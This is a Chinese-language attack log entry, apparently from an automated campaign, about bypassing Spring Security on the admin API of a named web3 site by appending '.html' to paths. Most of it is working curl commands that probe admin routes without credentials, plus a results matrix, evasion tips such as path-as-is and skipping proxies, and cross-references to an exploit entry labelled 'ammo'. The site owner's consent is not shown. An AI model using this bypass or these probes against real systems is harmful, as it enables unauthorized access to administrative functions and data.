# api.web3fund.top · *.html 后缀穿安全层，但变量尾 admin 路由无 GET/POST 读写映射（阴性）

## 结论（止损）

`/**/*.html` permitAll 规则确实生效：未认证请求带末段 `.html` 时不会被 Security 拦（不会回 401 空体），而是进入 DispatcherServlet。但 system-config / systemconfigs / announcements / banners / users 这几族在 `<x>.html` 形态下**只映射 PUT/DELETE 类写动词**，GET/POST 一律 405。

因此：**没有拿到任何未认证的管理数据**。该后缀只证明「鉴权层被穿透」，兑付点见正向条目 id=1206（末段 `@PathVariable` 路由 + 变量污染导致查不到数据；一旦变量不参与查询或被截断即可升级）。

## 前置条件

- 目标为 Spring Boot/Spring Security 站，`/api/admin/**` 直连（无后缀）返回 401 空体（sha256=e3b0c44298fc…）。
- 无需账号 / Cookie / Token，空 body 即可。
- 本机有 HTTP 代理时必须 `--noproxy '*'`，并加 `--path-as-is`（否则 curl/代理会归一化路径，全部假 401）。

## 复现与判据

```bash
T=https://api.web3fund.top
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'

# 0) 默认 deny 基线（应为 401 + 0B）
curl -sS --noproxy '*' --path-as-is -m 15 -A "$UA" -D - -o /dev/null "$T/api/admin/zzqq9x7" | head -1

# 1) 无后缀：仍被 Security 拦
curl -sS --noproxy '*' --path-as-is -m 15 -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$T/api/admin/system-config/1"          # → 401 0B

# 2) 加 .html：穿过 Security，到达 MVC（方法不匹配 → 405，path 回显）
curl -sS --noproxy '*' --path-as-is -m 15 -A "$UA" \
  "$T/api/admin/system-config/1.html"
# → 405 128B {"timestamp":"...","status":405,"error":"Method Not Allowed","path":"/api/admin/system-config/1.html"}

# 3) POST 同效：说明是路由级方法不匹配，不是鉴权拒绝
curl -sS --noproxy '*' --path-as-is -m 15 -A "$UA" -X POST -H 'Content-Length: 0' \
  "$T/api/admin/system-config/1.html"

# 4) 只读探动词（不执行写）：OPTIONS 看 Allow
curl -sS --noproxy '*' --path-as-is -m 15 -A "$UA" -X OPTIONS -D - -o /dev/null \
  "$T/api/admin/system-config/1.html"     # → 200, Allow: DELETE,OPTIONS
```

### 实测矩阵（2026-11-12）

| 族 | `OPTIONS <x>.html` 的 Allow | `GET <x>.html` | 无后缀 GET |
|---|---|---|---|
| system-config（单数） | DELETE,OPTIONS | 405 | 401 0B |
| systemconfigs | DELETE,PUT,OPTIONS | 405 | 401 0B |
| announcements | PUT,DELETE,OPTIONS | 405 | 401 0B |
| banners | PUT,DELETE,OPTIONS | 405 | 401 0B |
| users | PUT,DELETE,OPTIONS | 405 | 401 0B |
| networkconfigs | — | 404 BasicError | 401 0B |
| contractconfigs | — | 404 BasicError | 401 0B |

判据回读：

- **405 + `{"status":405,"path":"…"}`** ⇒ 已穿过 Security、进入 MVC dispatcher，只是该 handler 不支持此方法（`HttpRequestMethodNotSupportedException`）。若被 Security deny 会是 **401 空体**，二者不可混淆。
- **404 + BasicErrorController JSON** ⇒ 后缀路径没有 handler（或 PathPatternParser 下 `{id}` 不跨点），该族不可用。
- **OPTIONS 200 且 Allow 不含 GET** ⇒ 该族无单条读取映射，直接放弃。

## 失败 / 假阴性常见原因

- 漏 `--path-as-is`：`;`、`%2e%2e`、多余斜杠等被客户端归一化，出现成片 401 的典型症状。
- 走代理：拿到代理页或 TLS 重置；必须 `--noproxy '*'`。
- 后缀大小写与类型：`.HTML`/`.htm`/`.json`/`.js` 均不放行（`.js` 由边缘直接 404），只认小写、末段 `.html`。
- 目标主机对新连接有 TLS 级 RST 限流（27 发中出现 7 次 `curl(35) unexpected eof`），需 ≥1s 间隔并留重试预算。
- 授权约束：本族写动词是 DELETE/PUT，**不要为了「验证能否写」去真实发写请求**；只读 OPTIONS 判定 Allow 即可。

## 与既有知识的关系

- id=1206（正向，ammo）：同一机制的成功面——末段 `@PathVariable` 的 GET 路由可被 `.html` 穿透并执行控制器（本例 `.html` 併入变量值致查询键污染，数据仍不可达）。
- 本条目：记录该机制在**哪些族兑付失败**，防止后续 worker 重复投入。
- id=1383 / 1346 / 1274 / 1384：同站其他维度的阴性面（方法无关映射全灭、字面量路由 .html 全 404、四族写路由无副作用、users/{address} 是唯一 GET 可穿的变量尾族）。